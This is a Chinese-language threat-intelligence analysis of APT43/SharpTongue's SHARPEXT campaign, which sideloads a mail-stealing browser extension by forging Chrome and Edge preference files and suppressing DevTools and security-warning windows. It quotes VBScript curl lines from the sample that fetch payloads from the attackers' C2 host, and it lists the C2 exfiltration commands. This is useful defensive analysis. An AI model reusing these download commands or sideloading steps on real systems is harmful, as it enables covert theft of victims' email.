# [APT] APT43仿冒半岛政策文稿诱开恶意文档静默加载浏览器扩展SHARPEXT窃读邮件

* **攻击类型**：高危权限诱导 / 浏览器配置篡改与开发者模式恶意扩展静默侧载（Post-Exploitation Browser Extension Hijacking）
* **活跃时间与地区**：2018 年起由 Mandiant 持续追踪（`SHARPEXT` 自 2021 年 9 月起被 Volexity 连续观测逾一年，至 2022 年 7 月已演化至 `v3.0`；APT43 综合报告发布于 2023 年 3 月） · 韩国、日本、美国、欧洲（聚焦朝鲜半岛地缘政治、核政策、武器系统学者、智库、外交与国防及政府机构；2021 年曾重点转向医疗健康垂直行业） · Volexity 在多起应急响应中通过日志证实，`SHARPEXT` 已成功从多名受害者邮箱中**窃取数千封邮件**
* **涉事软件与样本**：
  * **攻击团伙**：`SharpTongue`（Volexity 追踪名，常被公开归类为 `Kimsuky` 体系；朝鲜背景）/ `APT43`（Mandiant 归因于朝鲜侦察总局 RGB 情报优先级任务，通过窃取并洗白加密货币/租用云算力挖矿实现“以罪养谍”自筹基础设施经费）
  * **目标受篡改浏览器**：Google Chrome、Microsoft Edge、Naver Whale（韩国本土广泛使用的 Chromium 内核浏览器）
  * **窃密目标网页邮箱**：Gmail、AOL Webmail
  * **恶意扩展与落地组件**：
    * 扩展名称：`SHARPEXT`（内部版本号已迭代至 `3.0`，落地目录 `%APPDATA%\Roaming\AF` 或 `%appdata%\AF`）
    * 扩展核心文件：`manifest.json`、`bg.js`、`dev.html`、`dev.js`、`128.png`
    * 安装与交互劫持脚本：恶意 VBScript 安装器、`pow.ps1`、`dev.ps1`（落地于 `%appdata%\Microsoft\`）
    * 被盗取与篡改的浏览器本地文件：`resources.pak`（含 Chromium HMAC 密钥种子）、用户 Windows `SID`、`Preferences`、`Secure Preferences`
  * **C2 下载地址（Volexity 实证截图）**：`https://worldinfocontact.club/[redacted]/cow.php?op=...`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：仿冒外交与学术人员开展社会工程学接触并前置侵入终端

* **行为序列与强迫交互**：
  1. APT43（SharpTongue）长期围绕朝鲜半岛地缘政治、核问题、武器系统与防务政策搜集目标履历，利用窃取的个人身份信息（PII）批量注册账号与域名，并伪造高度可信的外交、防务与学术领域虚构人设，或直接冒充目标业务领域内的关键人物开展社会工程学外联。
  2. 攻击者以涉朝及核政策研究、同行审稿或专题研讨等鱼叉诱饵首先突破目标工作站，获取本地命令执行权限后，**先行在后台窃取部署恶意扩展所需的四类主机专属敏感文件**：目标浏览器的 `resources.pak`（用于提取 Chromium 校验 HMAC 种子）、当前用户的 Windows `SID`（`S-ID`），以及目标原有的 `Preferences` 与 `Secure Preferences` 配置文件。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 攻击者捏造逼真的欺骗性人设并冒充外交与防务领域关键人士，向关注朝鲜问题、核议题、武器系统及地缘政治的美国、欧洲、日本与韩国政府及智库研究学者发起定向接触与投递。

#### 阶段 2：离线伪造浏览器 `super_mac` 签名并强杀进程静默侧载开发者扩展

* **行为序列与强迫交互**：
  1. 攻击者利用已窃取的 `resources.pak`、`SID` 及原始配置文件，在服务端离线计算出合法的 Chromium `super_mac` 校验值，构造出既保留受害者原有全部个人配置、又额外注入了本地未签名恶意扩展目录（`%APPDATA%\Roaming\AF`）与 `"DevTools"` 权限的新版 `Preferences` 和 `Secure Preferences` 文件，防止浏览器启动时因校验失败重置配置或引起用户察觉。
  2. 随后攻击者在受害者机器上执行定制 VBScript 安装脚本：通过 `curl` 从 C2（`worldinfocontact.club/[redacted]/cow.php`）拉取修改后的 `Preferences1`、`Secure Preferences1`、扩展文件（`bg.js`、`128.png`、`dev.html`、`dev.js`、`manifest.json`）以及 PowerShell 脚本（`pow.ps1`、`dev.ps1`），并隐藏窗口拉起 `pow.ps1`。
  3. `pow.ps1` 直接**强制终止受害者当前正在运行的浏览器进程**，将伪造的 `Preferences` 与 `Secure Preferences` 替换到位。用户重新打开 Chrome、Microsoft Edge 或 Naver Whale 时，浏览器即自动以开发者模式加载 `SHARPEXT` 扩展。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（此阶段通过离线伪造 `super_mac` 与替换配置文件绕过浏览器交互确认，直接静默完成加载）。

![阶段 2 实景（报告原图）：SharpTongue 用于下载 SHARPEXT 扩展组件、伪造浏览器首选项及拉起 pow.ps1/dev.ps1 的 VBScript 部署脚本](../../../assets/report_screenshots/p1_perm/www-volexity-com-1ddac1e8e7_05162e89.png)

#### 阶段 3：后台注入标签页标题信号、模拟快捷键强开 DevTools 并自动隐藏警告弹窗

* **行为序列与强迫交互**：
  1. 为突破普通扩展权限限制并实时拦截网页响应正文，`SHARPEXT` 依赖另一个常驻后台无限循环的 PowerShell 脚本 `dev.ps1`。
  2. 每当受害者切换活动标签页或加载网页时，`bg.js` 中的标签页监听器会自动在当前网页标题后拼接特定关键字标记（随版本为 `"05101190"` 或 `"Tab+"`）。
  3. `dev.ps1` 持续扫描 Chrome、Edge 与 Whale 进程，一旦捕获前景窗口标题出现 `"05101190"` 或 `"Tab+"`，立即向前台浏览器窗口发送模拟按键 **`Control+Shift+J`** 强制调出开发者工具（DevTools）面板；触发后 `bg.js` 立即抹除标题关键字。
  4. 紧接着，`dev.ps1` 立刻调用 Windows `ShowWindow()` API 并传入 `SW_HIDE` 标志**隐藏刚刚弹出的 DevTools 窗口**；同时由于 Microsoft Edge 在运行开发者模式扩展时会周期性弹出警示弹窗提示用户存在开发者模式扩展，**`dev.ps1` 亦持续轮询监测该安全提示窗口，一旦出现即刻调用 `ShowWindow(..., SW_HIDE)` 将其强行隐藏**，使受害者在完全无感知的状态下停留在正常浏览界面中。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（端侧提示压制行为）】**
> * 当 Edge 浏览器检测到扩展处于开发者模式并向用户周期性弹出安全警示窗口时，恶意脚本 `dev.ps1` 持续监测该警示窗口句柄并立即通过 `SW_HIDE` 将其隐藏，阻断用户读取并取消开发者模式风险提示。

#### 阶段 4：趁受害者日常浏览已登录网页邮箱直接读取 DOM/响应并回传数千封邮件

* **行为序列与强迫交互**：
  1. 受害者在不知情的情况下如常使用浏览器访问并登录 **Gmail** 或 **AOL** 网页版邮箱。由于 DevTools 已在隐藏状态下被激活，扩展组件 `dev.html` 与 `dev.js` 自动载入运行，向 `bg.js` 发送 `"inspect"`（上报受监控标签页 ID）与 `"packet"`（上报匹配的网页请求与响应正文）内部运行时消息。
  2. `bg.js` 运行时从 C2 动态拉取并 `eval()` 核心窃密脚本，直接解析用户已登录会话中的邮件正文与附件列表，甚至主动在当前会话上下文中伪造网页请求拉取更多历史邮件（如 AOL 邮件请求），并维护全局去重状态（已窃取邮件列表、已窃取附件列表、忽略发件人黑名单）。
  3. 窃密数据通过 HTTP POST 分门别类上传至 C2。由于全部操作完全寄生于受害者本人已通过身份验证与 MFA 的正常浏览器会话之中，**邮件服务商后台及账号“近期登录活动（account activity）”页面均不会记录任何异常异地登录或授权痕迹**，累计已从多名受害者处窃走数千封邮件。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **VBScript 多阶段拉取与无窗口提权执行（Volexity Figure 2 实证）**：通过 `cmd.exe /c` 批量 `curl` 下载扩展与伪造的 `Preferences1` / `Secure Preferences1`，再写入两个 VBS 启动器分别以隐藏窗口（`0, false`）调用 PowerShell（支持 `SysWOW64` 兼容路径）运行 `pow.ps1` 与 `dev.ps1`：
  ```vbscript
  cc1="curl -o ""%userprofile%\AppData\Local\Google\Chrome\User Data\Default\Preferences1"" https://worldinfocontact.club/[redacted]/cow.php?op=1Preferences"
  cc2="curl -o ""%userprofile%\AppData\Local\Google\Chrome\User Data\Default\Secure Preferences1"" https://worldinfocontact.club/[redacted]/cow.php?op=1SPreferences"
  cc3="curl -o ""%appdata%\AF\bg.js"" https://worldinfocontact.club/[redacted]/cow.php?op=1bg.js"
  ...
  cc8="curl -o ""%appdata%\Microsoft\pow.ps1"" https://worldinfocontact.club/[redacted]/cow.php?op=1powps1"
  cc9="curl -o ""%appdata%\Microsoft\dev.ps1"" https://worldinfocontact.club/[redacted]/cow.php?op=1devps1"
  ```
* **动态远程代码加载规避查杀（`bg.js`）**：早期版本将逻辑硬编码在扩展内部，新版 `SHARPEXT` 将核心解析与外传代码存放于 C2，运行时由 `bg.js` 下载并直接传入 `eval()` 执行，使本地静态扩展文件几乎不含明显恶意特征且可随时热更新。
* **扩展 C2 回传协议指令表（HTTP POST Data）**：
  * `mode=list`：获取已采集邮件清单，避免重复上传
  * `mode=domain` / `mode=newD&d=[data]`：同步及新增受害者浏览过的通信邮箱域名
  * `mode=black`：获取发件人忽略黑名单
  * `mode=attach&name=[data]&idx=[data]&body=[data]`：上传新窃取的邮件附件
  * `mode=attlist`：接收待窃取附件清单（含攻击者注释）
  * `mode=new&mid=[data]&mbody=[data]`：上传窃取的 Gmail 邮件内容
  * `mode=new_aol&mid=[data]&mbody=[data]`：上传窃取的 AOL 邮件内容

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Volexity: SharpTongue Deploys Mail-Stealing Browser Extension SHARPEXT](https://www.volexity.com/blog/2022/07/28/sharptongue-deploys-clever-mail-stealing-browser-extension-sharpext)
  * [Google Cloud Mandiant: APT43 North Korean Espionage Operations](https://cloud.google.com/blog/topics/threat-intelligence/apt43-north-korea-cybercrime-espionage)
